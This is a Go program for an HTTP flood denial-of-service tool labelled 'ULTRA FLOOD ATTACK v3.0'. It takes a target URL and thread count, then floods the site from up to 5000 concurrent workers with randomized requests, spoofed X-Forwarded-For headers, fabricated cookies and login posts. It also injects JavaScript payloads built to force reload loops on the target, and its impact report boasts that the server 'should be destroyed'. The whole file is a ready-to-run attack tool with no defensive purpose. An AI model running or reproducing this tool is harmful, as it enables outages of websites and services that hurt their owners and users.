package main

import (
	"bufio"
	"crypto/tls"
	"fmt"
	"math/rand"
	"net"
	"net/http"
	"net/url"
	"os"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

// ANSI Colors
const (
	BBlack   = "\033[1;30m"
	BRed     = "\033[1;31m"
	BGreen   = "\033[1;32m"
	BYellow  = "\033[1;33m"
	BBlue    = "\033[1;34m"
	BPurple  = "\033[1;35m"
	BCyan    = "\033[1;36m"
	BWhite   = "\033[1;37m"
	Reset    = "\033[0m"
)

// قوائم البيانات المضمنة مباشرة
var (
	AGENT_LIST = []string{
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0",
		"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
	}

	COOKIES_LIST = []map[string]string{
		{"session": "abc123", "token": "xyz789"},
		{"auth": "qwerty", "user_id": "12345"},
		{"csrf_token": "abcdef123456", "logged_in": "true"},
	}

	JS_BYPASS_PAYLOADS = []string{
		"<script>setInterval(function(){window.location.reload()},100)</script>",
		"<img src=x onerror='this.src=\"http://TARGET_HOST/?img=\"+Date.now()'>",
		"<script>for(let i=0;i<10;i++){fetch('http://TARGET_HOST/api/'+i)}</script>",
		"<iframe src='http://TARGET_HOST/' onload='this.contentWindow.location.reload()'></iframe>",
	}

	REFERERS = []string{
		"https://www.google.com/",
		"https://www.bing.com/",
		"https://duckduckgo.com/",
		"https://www.facebook.com/",
		"https://twitter.com/",
	}

	ACCEPT_LANGUAGES = []string{
		"en-US,en;q=0.9",
		"fr-FR,fr;q=0.9",
		"de-DE,de;q=0.9",
		"es-ES,es;q=0.9",
	}
)

// إحصائيات الهجوم
var (
	requestCount   int64
	successCount   int64
	errorCount     int64
	lastReqCount   int64
	running        bool = true
	startTime      time.Time
	statsMutex     sync.Mutex
)

// معلومات الهدف
type TargetInfo struct {
	URL      string
	Hostname string
	IP       string
	Path     string
	Port     int
	IsHTTPS  bool
}

func init() {
	rand.Seed(time.Now().UnixNano())
}

func printBanner() {
	fmt.Println(BRed + `
╔══════════════════════════════════╗
║     ULTRA FLOOD ATTACK v3.0     ║
║       HIGH SPEED MODE           ║
╚══════════════════════════════════╝` + Reset)
}

func getTargetInfo() TargetInfo {
	fmt.Println(BYellow + "\n[+] TARGET SETUP" + Reset)

	fmt.Print(BYellow + "[+] Target URL => " + BWhite)
	scanner := bufio.NewScanner(os.Stdin)
	scanner.Scan()
	site := strings.TrimSpace(scanner.Text())

	if !strings.HasPrefix(site, "http") {
		site = "http://" + site
	}

	parsedURL, err := url.Parse(site)
	if err != nil {
		fmt.Println(BRed + "[!] Invalid URL")
		os.Exit(1)
	}

	hostname := parsedURL.Hostname()
	path := parsedURL.Path
	if path == "" {
		path = "/"
	}

	port := parsedURL.Port()
	portNum := 80
	if port != "" {
		portNum, _ = strconv.Atoi(port)
	} else if parsedURL.Scheme == "https" {
		portNum = 443
	}

	ipAddr, err := net.LookupHost(hostname)
	if err != nil {
		fmt.Println(BRed + "[!] Could not resolve hostname")
		os.Exit(1)
	}

	ip := ipAddr[0]
	if len(ipAddr) == 0 {
		fmt.Println(BRed + "[!] Could not resolve hostname")
		os.Exit(1)
	}

	return TargetInfo{
		URL:      site,
		Hostname: hostname,
		IP:       ip,
		Path:     path,
		Port:     portNum,
		IsHTTPS:  parsedURL.Scheme == "https",
	}
}

func generateRandomString(length int) string {
	const chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	result := make([]byte, length)
	for i := range result {
		result[i] = chars[rand.Intn(len(chars))]
	}
	return string(result)
}

func buildRequestHeaders() http.Header {
	headers := http.Header{}
	headers.Set("User-Agent", AGENT_LIST[rand.Intn(len(AGENT_LIST))])
	headers.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8")
	headers.Set("Accept-Language", ACCEPT_LANGUAGES[rand.Intn(len(ACCEPT_LANGUAGES))])
	headers.Set("Accept-Encoding", "gzip, deflate, br")
	headers.Set("Connection", "keep-alive")
	headers.Set("Cache-Control", "no-cache")
	headers.Set("Pragma", "no-cache")
	headers.Set("Referer", REFERERS[rand.Intn(len(REFERERS))])
	headers.Set("Upgrade-Insecure-Requests", "1")

	if rand.Float32() > 0.3 {
		headers.Set("X-Forwarded-For", fmt.Sprintf("%d.%d.%d.%d",
			rand.Intn(255)+1, rand.Intn(255)+1, rand.Intn(255)+1, rand.Intn(255)+1))
	}

	if rand.Float32() > 0.7 {
		headers.Set("X-Requested-With", "XMLHttpRequest")
	}

	return headers
}

func createHTTPClient() *http.Client {
	return &http.Client{
		Timeout: 2 * time.Second,
		Transport: &http.Transport{
			TLSClientConfig:       &tls.Config{InsecureSkipVerify: true},
			MaxIdleConns:          1000,
			MaxConnsPerHost:       1000,
			MaxIdleConnsPerHost:   1000,
			IdleConnTimeout:       30 * time.Second,
			DisableKeepAlives:     false,
		},
	}
}

func sendHTTPRequest(target TargetInfo, client *http.Client, method string, payload string) bool {
	paths := []string{
		"/", "/index.html", "/home", "/main", "/app",
		"/api/v1/data", "/wp-admin", "/admin", "/login",
		"/search", "/products", "/blog", "/assets/main.js",
		"/css/style.css", "/images/logo.png",
	}

	path := paths[rand.Intn(len(paths))]
	fullURL := target.URL
	if !strings.HasSuffix(fullURL, "/") && !strings.HasPrefix(path, "/") {
		fullURL += "/"
	}
	fullURL += strings.TrimPrefix(path, "/")

	if rand.Float32() > 0.3 {
		params := url.Values{}
		for i := 0; i < rand.Intn(3)+1; i++ {
			params.Set(generateRandomString(rand.Intn(4)+3), generateRandomString(rand.Intn(4)+5))
		}
		fullURL += "?" + params.Encode()
	}

	req, err := http.NewRequest(method, fullURL, strings.NewReader(payload))
	if err != nil {
		return false
	}

	headers := buildRequestHeaders()
	for k, v := range headers {
		req.Header.Set(k, v[0])
	}

	if len(COOKIES_LIST) > 0 && rand.Float32() > 0.5 {
		cookie := COOKIES_LIST[rand.Intn(len(COOKIES_LIST))]
		for k, v := range cookie {
			req.AddCookie(&http.Cookie{Name: k, Value: v})
		}
	}

	resp, err := client.Do(req)
	if err != nil {
		return false
	}
	defer resp.Body.Close()

	return resp.StatusCode < 400
}

func httpFlood(target TargetInfo, threadID int, wg *sync.WaitGroup) {
	defer wg.Done()

	client := createHTTPClient()
	requestsPerBatch := 30 + rand.Intn(20)

	for running {
		for i := 0; i < requestsPerBatch && running; i++ {
			randNum := rand.Float32()
			var success bool

			switch {
			case randNum < 0.45:
				success = sendHTTPRequest(target, client, "GET", "")
			case randNum < 0.63:
				payloadData := url.Values{}
				for j := 0; j < rand.Intn(3)+1; j++ {
					payloadData.Set(generateRandomString(rand.Intn(6)+5), generateRandomString(rand.Intn(41)+10))
				}
				success = sendHTTPRequest(target, client, "POST", payloadData.Encode())
			case randNum < 0.73:
				success = sendHTTPRequest(target, client, "GET", "")
			case randNum < 0.83:
				jsonPayload := fmt.Sprintf(`{"id": %d, "data": "%s"}`,
					rand.Intn(99999)+1, generateRandomString(rand.Intn(81)+20))
				success = sendHTTPRequest(target, client, "POST", jsonPayload)
			case randNum < 0.88:
				loginData := url.Values{}
				loginData.Set("username", generateRandomString(rand.Intn(7)+6))
				loginData.Set("password", generateRandomString(rand.Intn(9)+8))
				success = sendHTTPRequest(target, client, "POST", loginData.Encode())
			default:
				if len(JS_BYPASS_PAYLOADS) > 0 {
					jsPayload := JS_BYPASS_PAYLOADS[rand.Intn(len(JS_BYPASS_PAYLOADS))]
					jsData := url.Values{}
					jsData.Set("input", jsPayload)
					jsData.Set("search", generateRandomString(8))
					jsData.Set("redirect", "http://"+target.Hostname+"/")
					success = sendHTTPRequest(target, client, "POST", jsData.Encode())
				} else {
					success = sendHTTPRequest(target, client, "GET", "")
				}
			}

			atomic.AddInt64(&requestCount, 1)
			if success {
				atomic.AddInt64(&successCount, 1)
			} else {
				atomic.AddInt64(&errorCount, 1)
			}
		}

		if rand.Float32() > 0.8 {
			time.Sleep(time.Duration(rand.Intn(10)) * time.Millisecond)
		}
	}
}

func printStats(duration int) {
	ticker := time.NewTicker(10 * time.Second) // كل 10 ثواني
	defer ticker.Stop()

	var lastTotal int64

	for range ticker.C {
		if !running {
			break
		}

		elapsed := time.Since(startTime).Seconds()
		totalReq := atomic.LoadInt64(&requestCount)
		totalSuccess := atomic.LoadInt64(&successCount)
		totalErrors := atomic.LoadInt64(&errorCount)

		requestsLast10s := totalReq - lastTotal
		rps := float64(requestsLast10s) / 10.0

		fmt.Printf(BGreen+"\n[STATS] Time: %.0fs | Last 10s: %d requests | RPS: %.1f\n"+Reset, elapsed, requestsLast10s, rps)
		fmt.Printf(BBlue+"  Total: %d | Success: %d | Errors: %d\n"+Reset, totalReq, totalSuccess, totalErrors)
		fmt.Println("────────────────────────────────")

		lastTotal = totalReq

		if duration > 0 && elapsed >= float64(duration) {
			running = false
			fmt.Println(BYellow + "\n[!] Attack completed" + Reset)
		}
	}
}

func main() {
	printBanner()

	target := getTargetInfo()

	for i := range JS_BYPASS_PAYLOADS {
		JS_BYPASS_PAYLOADS[i] = strings.ReplaceAll(JS_BYPASS_PAYLOADS[i], "TARGET_HOST", target.Hostname)
	}

	REFERERS = append(REFERERS, target.URL+"/")

	fmt.Print(BYellow + "[+] Threads (100-5000) => " + BWhite)
	var threadCount int
	fmt.Scan(&threadCount)

	if threadCount < 100 {
		threadCount = 100
	}
	if threadCount > 5000 {
		threadCount = 5000
	}

	fmt.Print(BYellow + "[+] Duration seconds (0=unlimited) => " + BWhite)
	var duration int
	fmt.Scan(&duration)

	fmt.Println(BBlue + "\n[+] CONFIGURATION:" + Reset)
	fmt.Println(BYellow + "  Target URL: " + BRed + target.URL)
	fmt.Println(BYellow + "  Target IP: " + BRed + target.IP)
	fmt.Println(BYellow + "  Threads: " + BRed + strconv.Itoa(threadCount))
	fmt.Println(BYellow + "  Duration: " + BRed + func() string {
		if duration == 0 {
			return "Unlimited"
		}
		return strconv.Itoa(duration) + " seconds"
	}())
	fmt.Println(BYellow + "  Stats Update: " + BCyan + "Every 10 seconds" + Reset)

	fmt.Println(BRed + "\n[!] Starting attack in 3 seconds..." + Reset)
	time.Sleep(3 * time.Second)

	startTime = time.Now()

	go printStats(duration)

	var wg sync.WaitGroup
	fmt.Println(BGreen + "\n[+] ATTACK STARTED!" + Reset)

	for i := 0; i < threadCount; i++ {
		wg.Add(1)
		go httpFlood(target, i, &wg)
	}

	if duration > 0 {
		time.Sleep(time.Duration(duration) * time.Second)
		running = false
	} else {
		fmt.Println(BYellow + "\n[!] Press Enter to stop attack" + Reset)
		bufio.NewReader(os.Stdin).ReadBytes('\n')
		running = false
	}

	wg.Wait()

	elapsed := time.Since(startTime).Seconds()
	totalReq := atomic.LoadInt64(&requestCount)
	totalSuccess := atomic.LoadInt64(&successCount)
	totalErrors := atomic.LoadInt64(&errorCount)

	fmt.Println(BRed + "\n" + strings.Repeat("=", 50) + Reset)
	fmt.Println(BGreen + "         FINAL RESULTS" + Reset)
	fmt.Println(BRed + strings.Repeat("=", 50) + Reset)

	fmt.Printf("%sDuration: %.1f seconds\n", BYellow, elapsed)
	fmt.Printf("Total Requests: %d\n", totalReq)
	fmt.Printf("Successful: %d\n", totalSuccess)
	fmt.Printf("Failed: %d\n", totalErrors)

	if elapsed > 0 {
		finalRPS := float64(totalReq) / elapsed
		successRate := 0.0
		if totalReq > 0 {
			successRate = (float64(totalSuccess) / float64(totalReq)) * 100
		}

		fmt.Printf("Average RPS: %.1f\n", finalRPS)
		fmt.Printf("Success Rate: %.1f%%\n", successRate)

		fmt.Println("\n" + BCyan + "[+] Attack Impact:" + Reset)
		if finalRPS > 10000 {
			fmt.Println(BGreen + "  ✓ EXTREME: Server should be destroyed! 💀" + Reset)
		} else if finalRPS > 6000 {
			fmt.Println(BGreen + "  ✓ HIGH: Server under extreme load" + Reset)
		} else if finalRPS > 3000 {
			fmt.Println(BYellow + "  ✓ MEDIUM: Good impact" + Reset)
		} else {
			fmt.Println(BYellow + "  ⚠ LOW: Try more threads" + Reset)
		}
	}

	fmt.Println(BPurple + "\n[+] Attack finished!" + Reset)
}
